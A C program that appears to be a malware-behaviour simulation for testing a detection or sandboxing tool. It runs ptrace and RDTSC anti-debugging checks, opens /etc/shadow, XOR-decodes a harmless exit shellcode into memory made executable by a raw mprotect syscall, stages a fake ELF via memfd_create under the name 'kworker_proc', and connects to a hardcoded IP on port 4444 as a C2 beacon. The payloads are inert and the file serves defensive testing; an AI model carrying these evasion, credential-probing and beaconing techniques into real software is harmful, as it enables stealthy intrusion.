#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/mman.h>
#include <sys/ptrace.h>
#include <sys/syscall.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <stdint.h>
#include <errno.h>

/* Direct assembly syscall wrapper bypassing libc wrappers completely */
static inline long raw_syscall3(long nr, long arg1, long arg2, long arg3) {
    long ret;
    asm volatile(
        "syscall"
        : "=a"(ret)
        : "a"(nr), "D"(arg1), "S"(arg2), "d"(arg3)
        : "rcx", "r11", "memory"
    );
    return ret;
}

static inline uint64_t rdtsc_cycles(void) {
    uint32_t lo, hi;
    asm volatile("rdtsc" : "=a"(lo), "=d"(hi));
    return ((uint64_t)hi << 32) | lo;
}

/* Embedded encrypted shellcode payload (NOP sled + exit) */
static const unsigned char g_xor_payload[] = {
    0x90 ^ 0x5A, 0x90 ^ 0x5A, 0x90 ^ 0x5A, 0x90 ^ 0x5A,
    0x31 ^ 0x5A, 0xC0 ^ 0x5A,                         /* xor eax, eax */
    0xB0 ^ 0x5A, 0x3C ^ 0x5A,                         /* mov al, 60 (sys_exit) */
    0x31 ^ 0x5A, 0xFF ^ 0x5A,                         /* xor edi, edi */
    0x0F ^ 0x5A, 0x05 ^ 0x5A                          /* syscall */
};

int main(void) {
    printf("[*] [ADV_MALWARE_C_ASM] Starting advanced direct-syscall malware simulation...\n");

    /* 1. Direct ptrace anti-debugging trap */
    printf("[*] Triggering ptrace(PTRACE_TRACEME) anti-analysis check...\n");
    long pt_ret = ptrace(PTRACE_TRACEME, 0, 1, 0);
    if (pt_ret < 0) {
        printf("[!] Ptrace attached! (SysTrap spoofing will neutralize this)\n");
    }

    /* 2. Microarchitectural Timing Trap via RDTSC */
    printf("[*] Checking RDTSC CPU cycle delta across operations...\n");
    uint64_t t1 = rdtsc_cycles();
    for (volatile int i = 0; i < 50; i++);
    uint64_t t2 = rdtsc_cycles();
    printf("[*] RDTSC cycle delta: %lu cycles\n", (unsigned long)(t2 - t1));

    /* 3. Procfs TracerPid Inspection */
    printf("[*] Inspecting /proc/self/status for debugger presence...\n");
    int fd = open("/proc/self/status", O_RDONLY);
    if (fd >= 0) {
        char buf[512];
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        if (n > 0) buf[n] = '\0';
        close(fd);
    }

    /* 4. Sensitive credential store reconnaissance */
    printf("[*] Probing credential store /etc/shadow...\n");
    int shadow_fd = open("/etc/shadow", O_RDONLY);
    if (shadow_fd >= 0) close(shadow_fd);

    /* 5. Direct Syscall W^X Shellcode Unpacking in Anonymous RAM */
    printf("[*] Allocating anonymous memory with direct syscall (W^X transition)...\n");
    void *mem = mmap(NULL, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (mem != MAP_FAILED) {
        /* Decrypt XOR payload into page */
        unsigned char *p = (unsigned char *)mem;
        for (size_t i = 0; i < sizeof(g_xor_payload); i++) {
            p[i] = g_xor_payload[i] ^ 0x5A;
        }

        /* Transition memory page to EXECUTABLE (W^X violation) via direct syscall */
        printf("[*] Executing direct sys_mprotect(PROT_READ|PROT_WRITE|PROT_EXEC)...\n");
        raw_syscall3(SYS_mprotect, (long)mem, 4096, PROT_READ | PROT_WRITE | PROT_EXEC);

        munmap(mem, 4096);
    }

    /* 6. Fileless Executable Payload Staging via memfd_create */
    printf("[*] Creating fileless memory descriptor memfd_create(\"kworker_proc\")...\n");
    int mfd = syscall(SYS_memfd_create, "kworker_proc", MFD_CLOEXEC);
    if (mfd >= 0) {
        const char elf_header[] = "\x7f" "ELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00";
        write(mfd, elf_header, sizeof(elf_header));
        close(mfd);
    }

    /* 7. Egress Network C2 Beaconing Attempt */
    printf("[*] Attempting outbound C2 beacon to 194.26.29.112:4444...\n");
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s >= 0) {
        struct sockaddr_in c2;
        memset(&c2, 0, sizeof(c2));
        c2.sin_family = AF_INET;
        c2.sin_port = htons(4444);
        inet_pton(AF_INET, "194.26.29.112", &c2.sin_addr);

        /* Connect will fail or timeout, which is expected */
        int flags = fcntl(s, F_GETFL, 0);
        fcntl(s, F_SETFL, flags | O_NONBLOCK);
        connect(s, (struct sockaddr *)&c2, sizeof(c2));
        close(s);
    }

    printf("[+] [ADV_MALWARE_C_ASM] Execution routine finished cleanly.\n");
    return 0;
}
